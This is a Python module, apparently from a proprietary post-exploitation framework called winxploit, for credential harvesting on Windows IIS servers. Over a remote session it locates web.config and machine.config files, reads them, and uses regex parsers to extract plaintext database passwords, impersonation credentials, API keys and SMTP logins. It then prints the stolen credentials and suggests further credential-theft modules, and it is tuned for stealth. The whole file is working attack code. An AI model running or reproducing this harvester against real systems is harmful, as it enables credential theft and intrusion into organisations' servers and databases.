"""
winxploit.modules.credential.file.web_config - IIS Web.config Parser
======================================================================

Searches for and parses IIS ``web.config`` files to extract connection
strings, application settings, and identity impersonation credentials.

**Mechanism**: ASP.NET applications store configuration in ``web.config``
XML files.  These frequently contain:

  - **Connection strings** -- Database credentials for SQL Server, MySQL,
    Oracle, etc. embedded in ``<connectionStrings>`` elements.
  - **appSettings** -- Application-specific key/value pairs that often
    include API keys, passwords, and tokens.
  - **Identity impersonation** -- Windows credentials used for
    impersonation in ``<identity>`` elements.
  - **SMTP credentials** -- Mail server authentication in
    ``<system.net><mailSettings>`` elements.
  - **Membership providers** -- Password and connection information in
    ``<membership>`` and ``<roleManager>`` elements.

Common locations:
  - ``C:\\inetpub\\wwwroot\\web.config``
  - ``C:\\inetpub\\wwwroot\\<app>\\web.config``
  - ``C:\\inetpub\\wwwroot\\<app>\\bin\\web.config``
  - Application-specific directories configured in IIS

Affected OS: Windows Server with IIS installed.

MITRE ATT&CK: T1552.001 (Unsecured Credentials: Credentials in Files)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Default search paths for IIS web.config files
# ---------------------------------------------------------------------------

_DEFAULT_SEARCH_PATHS = [
    r"C:\inetpub\wwwroot",
    r"C:\inetpub",
    r"C:\websites",
    r"C:\www",
]

# Regex patterns for extracting credentials from web.config
_CONNECTION_STRING_PATTERN = re.compile(
    r'<add\s+[^>]*connectionString\s*=\s*"([^"]+)"[^>]*/?>',
    re.IGNORECASE | re.DOTALL,
)

_CONNECTION_STRING_NAME_PATTERN = re.compile(
    r'<add\s+[^>]*name\s*=\s*"([^"]+)"[^>]*connectionString',
    re.IGNORECASE | re.DOTALL,
)

_IDENTITY_PATTERN = re.compile(
    r'<identity\s+[^>]*impersonate\s*=\s*"true"[^>]*/?>',
    re.IGNORECASE,
)

_APP_SETTING_PATTERN = re.compile(
    r'<add\s+key\s*=\s*"([^"]+)"\s+value\s*=\s*"([^"]+)"\s*/?>',
    re.IGNORECASE,
)

_SMTP_PATTERN = re.compile(
    r'<network\s+[^>]*host\s*=\s*"([^"]*)"[^>]*/?>',
    re.IGNORECASE,
)

# Connection string credential patterns
_CS_USER_PATTERNS = [
    re.compile(r'User\s*Id\s*=\s*([^;]+)', re.IGNORECASE),
    re.compile(r'uid\s*=\s*([^;]+)', re.IGNORECASE),
    re.compile(r'User\s*=\s*([^;]+)', re.IGNORECASE),
    re.compile(r'username\s*=\s*([^;]+)', re.IGNORECASE),
]

_CS_PASSWORD_PATTERNS = [
    re.compile(r'Password\s*=\s*([^;]+)', re.IGNORECASE),
    re.compile(r'pwd\s*=\s*([^;]+)', re.IGNORECASE),
]

_CS_SERVER_PATTERNS = [
    re.compile(r'Data\s+Source\s*=\s*([^;]+)', re.IGNORECASE),
    re.compile(r'Server\s*=\s*([^;]+)', re.IGNORECASE),
    re.compile(r'Host\s*=\s*([^;]+)', re.IGNORECASE),
]

_CS_DATABASE_PATTERNS = [
    re.compile(r'Initial\s+Catalog\s*=\s*([^;]+)', re.IGNORECASE),
    re.compile(r'Database\s*=\s*([^;]+)', re.IGNORECASE),
]

# appSettings keys that often contain credentials
_SENSITIVE_KEYS = [
    "password", "passwd", "pwd", "secret", "apikey", "api_key",
    "api-key", "token", "access_token", "accesstoken", "auth",
    "connectionstring", "conn_str", "connstr", "credentials",
    "smtp", "mail", "email", "key", "private", "encryption",
    "signing", "jwt", "bearer", "oauth", "client_secret",
    "aws_secret", "azure", "storage_key",
]

# Identity impersonation attribute patterns
_IDENTITY_USER_PATTERN = re.compile(
    r'userName\s*=\s*"([^"]+)"', re.IGNORECASE,
)
_IDENTITY_PASS_PATTERN = re.compile(
    r'password\s*=\s*"([^"]+)"', re.IGNORECASE,
)

# SMTP credential patterns
_SMTP_USER_PATTERN = re.compile(
    r'userName\s*=\s*"([^"]+)"', re.IGNORECASE,
)
_SMTP_PASS_PATTERN = re.compile(
    r'password\s*=\s*"([^"]+)"', re.IGNORECASE,
)


class WebConfigModule(BaseModule):
    """Parse IIS web.config files for connection strings and credentials.

    Searches common IIS web application directories for ``web.config``
    files and parses them to extract:

    1. **Connection strings** -- SQL Server, MySQL, Oracle, PostgreSQL
       credentials from ``<connectionStrings>`` sections.
    2. **appSettings** -- Application-level secrets from ``<appSettings>``
       key/value pairs matching known credential patterns.
    3. **Identity impersonation** -- Windows credentials used for
       ASP.NET impersonation.
    4. **SMTP settings** -- Mail server credentials from
       ``<system.net>`` configuration.

    The module performs recursive file searches when enabled, scanning
    all subdirectories under the configured search paths for web.config
    files at any nesting level.
    """

    # -- Module metadata ---------------------------------------------------

    name = "credential/file/web_config"
    description = (
        "Parse IIS web.config files for connection strings, "
        "appSettings credentials, and identity impersonation"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1552/001/",
        "https://docs.microsoft.com/en-us/aspnet/core/host-and-deploy/"
        "iis/web-config",
        "https://pentestlab.blog/2017/04/19/stored-credentials/",
    ]
    mitre_attack = ["T1552.001"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.STEALTH
    opsec_artifacts = [
        "File system reads of IIS configuration files",
        "Directory listing commands (dir, type -- low noise)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        """Register configurable options."""
        self.register_option(
            name="SESSION",
            description="Active session ID to the target host",
            option_type=OptionType.INTEGER,
            required=True,
        )
        self.register_option(
            name="SEARCH_PATHS",
            description=(
                "Comma-separated list of root directories to search "
                "(default: C:\\inetpub\\wwwroot)"
            ),
            option_type=OptionType.STRING,
            required=False,
            default=None,
        )
        self.register_option(
            name="RECURSIVE",
            description="Search directories recursively for web.config files",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="INCLUDE_APP_SETTINGS",
            description="Parse appSettings for sensitive key/value pairs",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="INCLUDE_MACHINE_CONFIG",
            description=(
                "Also check machine.config and root web.config "
                "in .NET Framework directories"
            ),
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check if IIS is installed and web.config files are accessible.

        Verifies the presence of the IIS service and checks for the
        default wwwroot directory.
        """
        try:
            # Check if IIS is installed (check for state=4 to be locale-safe)
            stdout, _, rc = await self._exec(
                session, 'sc query W3SVC 2>nul',
            )
            iis_running = rc == 0 and stdout and (
                "RUNNING" in stdout.upper() or "STATE" in stdout.upper() and "4" in stdout
            )

            # Check for inetpub directory
            stdout_dir, _, rc_dir = await self._exec(
                session, 'if exist "C:\\inetpub\\wwwroot" echo FOUND',
            )
            wwwroot_exists = rc_dir == 0 and "FOUND" in (stdout_dir or "")

            # Check for any web.config files
            has_configs = False
            if wwwroot_exists:
                stdout_cfg, _, rc_cfg = await self._exec(
                    session,
                    'dir /b /s "C:\\inetpub\\wwwroot\\web.config" 2>nul',
                )
                has_configs = rc_cfg == 0 and bool(stdout_cfg and stdout_cfg.strip())

            if has_configs:
                config_count = len([
                    l for l in (stdout_cfg or "").splitlines() if l.strip()
                ])
                return CheckResult.likely_vulnerable(
                    confidence=0.85,
                    details=(
                        f"IIS {'is running' if iis_running else 'detected'}. "
                        f"Found {config_count} web.config file(s) in wwwroot."
                    ),
                )

            if wwwroot_exists or iis_running:
                return CheckResult.likely_vulnerable(
                    confidence=0.50,
                    details=(
                        f"IIS {'is running' if iis_running else 'detected'} "
                        "but no web.config files found in default location."
                    ),
                )

            return CheckResult.not_vulnerable(
                details="IIS does not appear to be installed",
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Search for and parse web.config files.

        Workflow:
            1. Build search path list.
            2. Find all web.config files.
            3. Parse each file for credentials.
            4. Report extracted credentials.

        Returns:
            ModuleResult with extracted credentials and config details.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        structured: dict[str, Any] = {}

        output_lines.append("[*] Web.config Credential Parser - Starting")
        output_lines.append(f"[*] Target: {session.host}")

        try:
            # Build search paths
            search_paths = self._build_search_paths()
            recursive = self.get_option("RECURSIVE")

            output_lines.append(
                f"[*] Search paths: {', '.join(search_paths)}"
            )
            output_lines.append(
                f"[*] Recursive search: {'Yes' if recursive else 'No'}"
            )

            # Find all web.config files
            config_files = await self._find_config_files(
                session, search_paths, recursive, output_lines,
            )

            # Also check machine.config and root web.config
            if self.get_option("INCLUDE_MACHINE_CONFIG"):
                machine_configs = await self._find_machine_configs(
                    session, output_lines,
                )
                config_files.extend(machine_configs)

            output_lines.append(
                f"[*] Found {len(config_files)} configuration file(s)"
            )

            # Parse each file
            all_findings: list[dict[str, Any]] = []

            for config_path in config_files:
                output_lines.append(f"\n[*] Parsing: {config_path}")

                stdout, _, rc = await self._exec(
                    session, f'type "{config_path}" 2>nul',
                )
                if rc != 0 or not stdout:
                    output_lines.append("    [-] Unable to read file")
                    continue

                findings = self._parse_web_config(
                    stdout, config_path, output_lines,
                )
                all_findings.extend(findings)

                for finding in findings:
                    if finding.get("password"):
                        credentials.append(
                            CredentialInfo(
                                cred_type=finding.get("cred_type", "plaintext"),
                                domain=finding.get("domain", "."),
                                username=finding.get("username", ""),
                                value=finding.get("password", ""),
                                source=f"web.config: {config_path}",
                            )
                        )

            structured["files_found"] = len(config_files)
            structured["findings"] = all_findings
            structured["credentials_count"] = len(credentials)

            # Summary
            output_lines.append("")
            output_lines.append("=" * 55)
            output_lines.append("  WEB.CONFIG CREDENTIAL RESULTS")
            output_lines.append("=" * 55)
            output_lines.append(
                f"  Config files found:    {len(config_files)}"
            )
            output_lines.append(
                f"  Total findings:        {len(all_findings)}"
            )
            output_lines.append(
                f"  Credentials extracted: {len(credentials)}"
            )

            if credentials:
                output_lines.append("")
                output_lines.append("  Extracted Credentials:")
                output_lines.append("  " + "-" * 53)
                for cred in credentials:
                    output_lines.append(
                        f"    {cred.username}: {cred.value}"
                    )
                    output_lines.append(f"    Source: {cred.source}")
                    output_lines.append("")

            output_lines.append("=" * 55)

            end_time = datetime.now(UTC)
            return ModuleResult.ok(
                output="\n".join(output_lines),
                structured_data=structured,
                credentials_found=credentials,
                mitre_techniques_used=["T1552.001"],
                next_recommended=[
                    "credential/file/unattend",
                    "credential/file/ps_history",
                ],
                start_time=start_time,
                end_time=end_time,
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Web.config search failed: {exc}",
                output="\n".join(output_lines),
            )

    async def cleanup(self, session: Any) -> bool:
        """No cleanup needed -- this module only reads files."""
        return True

    # ======================================================================
    # File discovery
    # ======================================================================

    def _build_search_paths(self) -> list[str]:
        """Build the list of root directories to search."""
        custom = self.get_option("SEARCH_PATHS")
        if custom:
            paths = []
            for p in custom.split(","):
                p = p.strip()
                if not p:
                    continue
                try:
                    sanitize_command_arg(p)
                    paths.append(p)
                except ValueError:
                    logger.warning("Skipping unsafe search path: %r", p)
            return paths
        return list(_DEFAULT_SEARCH_PATHS)

    async def _find_config_files(
        self,
        session: Any,
        search_paths: list[str],
        recursive: bool,
        output_lines: list[str],
    ) -> list[str]:
        """Find web.config files in the specified search paths.

        Returns:
            List of full file paths to web.config files.
        """
        config_files: list[str] = []
        seen: set[str] = set()

        for base_path in search_paths:
            if recursive:
                stdout, _, rc = await self._exec(
                    session,
                    f'dir /b /s "{base_path}\\web.config" 2>nul',
                )
            else:
                stdout, _, rc = await self._exec(
                    session,
                    f'if exist "{base_path}\\web.config" '
                    f'echo {base_path}\\web.config',
                )

            if rc == 0 and stdout:
                for line in stdout.splitlines():
                    path = line.strip()
                    if path and path.lower() not in seen:
                        seen.add(path.lower())
                        config_files.append(path)

        return config_files

    async def _find_machine_configs(
        self,
        session: Any,
        output_lines: list[str],
    ) -> list[str]:
        """Find machine.config and root web.config files.

        These framework-level configuration files can also contain
        connection strings and other credentials.
        """
        configs: list[str] = []
        framework_dirs = [
            r"C:\Windows\Microsoft.NET\Framework\v4.0.30319\Config",
            r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config",
            r"C:\Windows\Microsoft.NET\Framework\v2.0.50727\CONFIG",
            r"C:\Windows\Microsoft.NET\Framework64\v2.0.50727\CONFIG",
        ]

        for fw_dir in framework_dirs:
            for config_name in ["machine.config", "web.config"]:
                config_path = f"{fw_dir}\\{config_name}"
                stdout, _, rc = await self._exec(
                    session, f'if exist "{config_path}" echo FOUND',
                )
                if rc == 0 and "FOUND" in (stdout or ""):
                    configs.append(config_path)

        if configs:
            output_lines.append(
                f"[*] Found {len(configs)} machine/framework config file(s)"
            )

        return configs

    # ======================================================================
    # Parsing
    # ======================================================================

    def _parse_web_config(
        self,
        content: str,
        file_path: str,
        output_lines: list[str],
    ) -> list[dict[str, Any]]:
        """Parse a web.config file for credential information.

        Extracts:
            - Connection strings with embedded credentials
            - Identity impersonation settings
            - Sensitive appSettings values
            - SMTP mail credentials

        Args:
            content:      File content as a string.
            file_path:    Source file path.
            output_lines: Output accumulator.

        Returns:
            List of finding dictionaries.
        """
        findings: list[dict[str, Any]] = []

        # 1. Connection strings
        cs_findings = self._parse_connection_strings(content, file_path)
        if cs_findings:
            output_lines.append(
                f"    [+] Found {len(cs_findings)} connection string(s)"
            )
            findings.extend(cs_findings)

        # 2. Identity impersonation
        id_findings = self._parse_identity(content, file_path)
        if id_findings:
            output_lines.append(
                "    [+] Found identity impersonation credentials"
            )
            findings.extend(id_findings)

        # 3. appSettings
        if self.get_option("INCLUDE_APP_SETTINGS"):
            app_findings = self._parse_app_settings(content, file_path)
            if app_findings:
                output_lines.append(
                    f"    [+] Found {len(app_findings)} sensitive appSetting(s)"
                )
                findings.extend(app_findings)

        # 4. SMTP settings
        smtp_findings = self._parse_smtp_settings(content, file_path)
        if smtp_findings:
            output_lines.append(
                "    [+] Found SMTP credentials"
            )
            findings.extend(smtp_findings)

        return findings

    @staticmethod
    def _parse_connection_strings(
        content: str, file_path: str,
    ) -> list[dict[str, Any]]:
        """Extract credentials from <connectionStrings> elements."""
        findings: list[dict[str, Any]] = []

        # Find connection string name for context
        names: dict[str, str] = {}
        for match in re.finditer(
            r'<add\s+[^>]*name\s*=\s*"([^"]+)"[^>]*'
            r'connectionString\s*=\s*"([^"]+)"',
            content, re.IGNORECASE | re.DOTALL,
        ):
            names[match.group(2)] = match.group(1)

        for match in _CONNECTION_STRING_PATTERN.finditer(content):
            conn_str = match.group(1)

            # Extract components
            username = ""
            password = ""
            server = ""
            database = ""

            for pattern in _CS_USER_PATTERNS:
                um = pattern.search(conn_str)
                if um:
                    username = um.group(1).strip().strip("'\"")
                    break

            for pattern in _CS_PASSWORD_PATTERNS:
                pm = pattern.search(conn_str)
                if pm:
                    password = pm.group(1).strip().strip("'\"")
                    break

            for pattern in _CS_SERVER_PATTERNS:
                sm = pattern.search(conn_str)
                if sm:
                    server = sm.group(1).strip().strip("'\"")
                    break

            for pattern in _CS_DATABASE_PATTERNS:
                dm = pattern.search(conn_str)
                if dm:
                    database = dm.group(1).strip().strip("'\"")
                    break

            if password:
                cs_name = names.get(conn_str, "(unnamed)")
                findings.append({
                    "type": "connection_string",
                    "name": cs_name,
                    "username": username,
                    "password": password,
                    "server": server,
                    "database": database,
                    "connection_string": conn_str,
                    "domain": ".",
                    "cred_type": "plaintext",
                    "file": file_path,
                })

        return findings

    @staticmethod
    def _parse_identity(
        content: str, file_path: str,
    ) -> list[dict[str, Any]]:
        """Extract identity impersonation credentials."""
        findings: list[dict[str, Any]] = []

        for match in _IDENTITY_PATTERN.finditer(content):
            element = match.group(0)

            username = ""
            password = ""
            domain = "."

            um = _IDENTITY_USER_PATTERN.search(element)
            if um:
                username = um.group(1)

            pm = _IDENTITY_PASS_PATTERN.search(element)
            if pm:
                password = pm.group(1)

            if username and password:
                # Split domain\user
                if "\\" in username:
                    parts = username.split("\\", 1)
                    domain = parts[0]
                    username = parts[1]

                findings.append({
                    "type": "identity_impersonation",
                    "username": username,
                    "password": password,
                    "domain": domain,
                    "cred_type": "plaintext",
                    "file": file_path,
                })

        return findings

    @staticmethod
    def _parse_app_settings(
        content: str, file_path: str,
    ) -> list[dict[str, Any]]:
        """Extract sensitive values from appSettings."""
        findings: list[dict[str, Any]] = []

        for match in _APP_SETTING_PATTERN.finditer(content):
            key = match.group(1)
            value = match.group(2)

            # Check if the key name suggests sensitive content
            key_lower = key.lower()
            is_sensitive = any(
                term in key_lower for term in _SENSITIVE_KEYS
            )

            if is_sensitive and value:
                findings.append({
                    "type": "app_setting",
                    "key": key,
                    "username": key,
                    "password": value,
                    "domain": ".",
                    "cred_type": "plaintext",
                    "file": file_path,
                })

        return findings

    @staticmethod
    def _parse_smtp_settings(
        content: str, file_path: str,
    ) -> list[dict[str, Any]]:
        """Extract SMTP mail server credentials."""
        findings: list[dict[str, Any]] = []

        # Look for network elements within mailSettings
        smtp_section = re.search(
            r'<smtp\b[^>]*>(.*?)</smtp>',
            content,
            re.IGNORECASE | re.DOTALL,
        )
        if not smtp_section:
            return findings

        section = smtp_section.group(1)

        # Find network element
        network_match = re.search(
            r'<network\s+([^>]+)/?>',
            section,
            re.IGNORECASE,
        )
        if not network_match:
            return findings

        network_attrs = network_match.group(1)

        host = ""
        username = ""
        password = ""

        host_match = re.search(r'host\s*=\s*"([^"]+)"', network_attrs, re.IGNORECASE)
        if host_match:
            host = host_match.group(1)

        user_match = _SMTP_USER_PATTERN.search(network_attrs)
        if user_match:
            username = user_match.group(1)

        pass_match = _SMTP_PASS_PATTERN.search(network_attrs)
        if pass_match:
            password = pass_match.group(1)

        if username and password:
            findings.append({
                "type": "smtp",
                "host": host,
                "username": username,
                "password": password,
                "domain": ".",
                "cred_type": "plaintext",
                "file": file_path,
            })

        return findings

    # ======================================================================
    # Utility
    # ======================================================================

    async def _exec(
        self, session: Any, command: str,
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
